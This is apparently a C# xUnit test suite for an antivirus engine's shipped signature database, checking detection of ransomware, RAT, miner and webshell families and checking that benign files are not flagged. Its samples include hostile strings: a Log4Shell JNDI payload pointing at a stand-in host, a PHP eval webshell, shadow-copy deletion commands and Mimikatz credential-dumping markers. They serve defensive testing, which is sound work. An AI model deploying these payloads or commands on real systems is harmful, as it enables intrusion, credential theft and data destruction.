using System.IO.Compression;
using System.Runtime.CompilerServices;
using System.Text;
using Manticore.Core;
using Manticore.Core.Models;
using Manticore.Core.Signatures;
using Xunit;

namespace Manticore.Tests;

/// <summary>Guards the database that ships in data/signatures.json: every rule must parse and fire.</summary>
public sealed class SignatureCoverageTests : IDisposable
{
    private readonly string _dir = Path.Combine(Path.GetTempPath(), "manticore-sigs", Guid.NewGuid().ToString("N"));

    public SignatureCoverageTests() => Directory.CreateDirectory(_dir);

    public void Dispose()
    {
        try { Directory.Delete(_dir, true); } catch (IOException) { }
    }

    private static string DatabasePath([CallerFilePath] string origin = "")
    {
        // اول پوشهٔ data کنار خروجی تست‌ها (در CI همیشه موجود است)، بعد مسیر منبع.
        var beside = Path.Combine(AppContext.BaseDirectory, "data", "signatures.json");
        if (File.Exists(beside)) return beside;
        return Path.GetFullPath(Path.Combine(Path.GetDirectoryName(origin)!, "..", "..", "data", "signatures.json"));
    }

    private ManticoreEngine Engine() => new(SignatureDatabase.LoadFromFile(DatabasePath()));

    private FileScanResult Scan(ManticoreEngine engine, string name, string content)
    {
        var path = Path.Combine(_dir, name);
        File.WriteAllText(path, content, Encoding.ASCII);
        return engine.ScanFile(path);
    }

    [Fact]
    public void ShippedDatabase_ParsesEveryRule_AndCoversFamilies()
    {
        var db = SignatureDatabase.LoadFromFile(DatabasePath());
        Assert.Empty(db.LoadWarnings);
        Assert.True(db.Count >= 45, $"only {db.Count} signatures in the shipped database");
        Assert.True(db.Rules.Count >= 40, $"only {db.Rules.Count} rules parsed");
        foreach (var name in new[]
                 {
                     "Ransomware.WannaCry", "Ransomware.LockBit", "Ransomware.BlackCat.ALPHV",
                     "Ransomware.Conti", "Ransomware.REvil.Sodinokibi", "Ransomware.Ryuk",
                     "Behavior.Ransomware.ShadowCopyDeletion", "Wiper.NotPetya",
                     "Infostealer.RedLine", "RAT.njRAT", "RAT.Remcos", "Loader.CobaltStrike.Beacon",
                     "Botnet.Mirai", "Miner.XMRig", "Webshell.ChinaChopper", "Exploit.Log4Shell",
                     "Behavior.Credential.LsassDump", "Behavior.DefenseEvasion.AmsiBypass"
                 })
            Assert.Contains(db.Entries, e => e.Name == name);
    }

    [Fact]
    public void ShippedDatabase_DetectsKnownFamilies()
    {
        var engine = Engine();
        var samples = new (string File, string Content, string Threat)[]
        {
            ("wcry.dat", "MZ WanaCrypt0r 2.0 payload tasksche.exe drops file.WNCRY", "Ransomware.WannaCry"),
            ("lockbit.dat", "LockBit 3.0 affiliate build Restore-My-Files.txt ext .lockbit", "Ransomware.LockBit"),
            ("conti.dat", "CONTI encryptor v3 marker .conti mutex", "Ransomware.Conti"),
            ("shadow.bat", "vssadmin delete shadows /all /quiet\nwbadmin delete catalog -quiet", "Behavior.Ransomware.ShadowCopyDeletion"),
            ("miner.dat", "xmrig --url stratum+tcp://pool.example:3333 --donate-level 1", "Miner.XMRig"),
            ("redline.dat", "cfg namespace RedLine Stealer grabber", "Infostealer.RedLine"),
            ("log4shell.dat", "GET /?x=${jndi:ldap://evil.example/a} HTTP/1.1", "Exploit.Log4Shell"),
            ("shell.php", "<?php @eval($_POST['cmd']); ?>", "Webshell.ChinaChopper"),
            ("lsass.dat", "MiniDumpWriteDump dbghelp.dll dump of lsass.exe memory", "Behavior.Credential.LsassDump"),
            ("beacon.dat", "\\\\.\\pipe\\msagent_123 server profile MSSE-4.9", "Loader.CobaltStrike.Beacon")
        };

        foreach (var (file, content, expected) in samples)
        {
            var result = Scan(engine, file, content);
            Assert.True(result.IsThreat, $"{file} was not detected");
            Assert.Equal(expected, result.Threat!.ThreatName);
        }
    }

    [Fact]
    public void ShippedDatabase_LeavesBusinessDocumentsAlone()
    {
        var engine = Engine();
        var benign = new (string File, string Content)[]
        {
            ("report.txt", "The quarterly report lists revenue by region. See the shared drive for details."),
            ("cars.txt", "Redline sports car review: 0-60 in 3.9 seconds, tested on a closed track."),
            ("notes.md", "Release notes: fixed the installer and improved the dashboard layout."),
            ("invoice.txt", "Invoice 4021 is due on 30 March. Total 1,240 USD, paid by card.")
        };

        foreach (var (file, content) in benign)
        {
            var result = Scan(engine, file, content);
            Assert.False(result.IsThreat, $"{file} was flagged as {result.Threat?.ThreatName}");
        }
    }

    [Fact]
    public void ShippedDatabase_DetectsEicarByHashPatternAndRule()
    {
        var db = SignatureDatabase.LoadFromFile(DatabasePath());
        const string eicar = @"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";
        Assert.Contains("275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f", db.Sha256Map.Keys);
        Assert.Contains("44d88612fea8a8f36de82e1278abb02f", db.Md5Map.Keys);

        var engine = new ManticoreEngine(db);
        var result = Scan(engine, "eicar.com", eicar);
        Assert.True(result.IsThreat, "shipped database must detect EICAR");
        Assert.Equal("EICAR-Test-File", result.Threat!.ThreatName);
        Assert.Equal(DetectionType.TestFile, result.Threat.DetectionType);
    }

    [Fact]
    public void ShippedDatabase_DetectsWideHexRules()
    {
        var db = SignatureDatabase.LoadFromFile(DatabasePath());
        Assert.Contains(db.Entries, e => e.Name == "Ransomware.WannaCry.WideMarkers");
        Assert.Contains(db.Entries, e => e.Name == "Behavior.Credential.Mimikatz.Wide");

        var path = Path.Combine(_dir, "wide.bin");
        var payload = Encoding.Unicode.GetBytes("prefix sekurlsa::logonpasswords suffix");
        File.WriteAllBytes(path, payload);
        var result = new ManticoreEngine(db).ScanFile(path);
        Assert.True(result.IsThreat, "UTF-16LE marker must match the hex rule");
        Assert.Equal("Behavior.Credential.Mimikatz.Wide", result.Threat!.ThreatName);
    }

    [Fact]
    public void ShippedDatabase_LeavesAdminScriptsAndConfigsAlone()
    {
        var engine = Engine();
        var benign = new (string File, string Content)[]
        {
            ("cleanup.ps1", "Get-ChildItem -Path C:\\Temp -File | Where-Object { $_.LastWriteTime -lt (Get-Date).AddDays(-7) } | Remove-Item -Verbose\nWrite-Host 'cleanup done'"),
            ("build.bat", "@echo off\nset CONFIG=Release\ndotnet build Manticore.sln -c %CONFIG%\nif errorlevel 1 exit /b 1\ndotnet test tests\\Manticore.Tests -c %CONFIG%"),
            ("appsettings.json", "{ \"Logging\": { \"LogLevel\": { \"Default\": \"Information\" } }, \"AllowedHosts\": \"*\" }"),
            ("index.html", "<!doctype html><html><head><title>Dashboard</title></head><body><h1>Status: OK</h1></body></html>"),
            ("deploy.yml", "name: deploy\non: push\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - run: dotnet test"),
            ("meeting.txt", "Minutes: the team reviewed firewall rules and agreed to rotate backup drives monthly.")
        };

        foreach (var (file, content) in benign)
        {
            var result = Scan(engine, file, content);
            Assert.False(result.IsThreat, $"{file} was flagged as {result.Threat?.ThreatName}");
        }
    }

    [Fact]
    public void ShippedDatabase_DetectsEicarInThreeLevelNestedArchive()
    {
        var engine = Engine();
        const string eicar = @"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";
        byte[] inner = ZipBytes("eicar.com", Encoding.ASCII.GetBytes(eicar));
        byte[] mid = ZipBytes("inner.zip", inner);
        byte[] outer = ZipBytes("mid.zip", mid);
        var path = Path.Combine(_dir, "nested.zip");
        File.WriteAllBytes(path, outer);
        var result = engine.ScanFile(path);
        Assert.True(result.IsThreat, "EICAR inside a 3-level archive must be detected");
        Assert.Equal("EICAR-Test-File", result.Threat!.ThreatName);
    }

    [Fact]
    public void SignatureDatabase_OrdersRulesBySeverityThenConfidence()
    {
        var db = SignatureDatabase.Parse("""
            {
              "Version": "test",
              "Entries": [
                { "Name": "LowRule", "Severity": "Low", "Confidence": 99, "Rule": "rule LowRule { meta: family = \"Test\" strings: $a = \"alpha\" ascii condition: all of them }" },
                { "Name": "CriticalRule", "Severity": "Critical", "Confidence": 80, "Rule": "rule CriticalRule { meta: family = \"Test\" strings: $a = \"beta\" ascii condition: all of them }" },
                { "Name": "HighRule", "Severity": "High", "Confidence": 95, "Rule": "rule HighRule { meta: family = \"Test\" strings: $a = \"gamma\" ascii condition: all of them }" }
              ]
            }
            """);

        Assert.Equal(new[] { "CriticalRule", "HighRule", "LowRule" },
            db.Rules.Select(r => r.Source.Name).ToArray());
    }

    private static byte[] ZipBytes(string entryName, byte[] content)
    {
        using var ms = new MemoryStream();
        using (var zip = new ZipArchive(ms, ZipArchiveMode.Create, leaveOpen: true))
        {
            var entry = zip.CreateEntry(entryName);
            using var stream = entry.Open();
            stream.Write(content);
        }
        return ms.ToArray();
    }
}
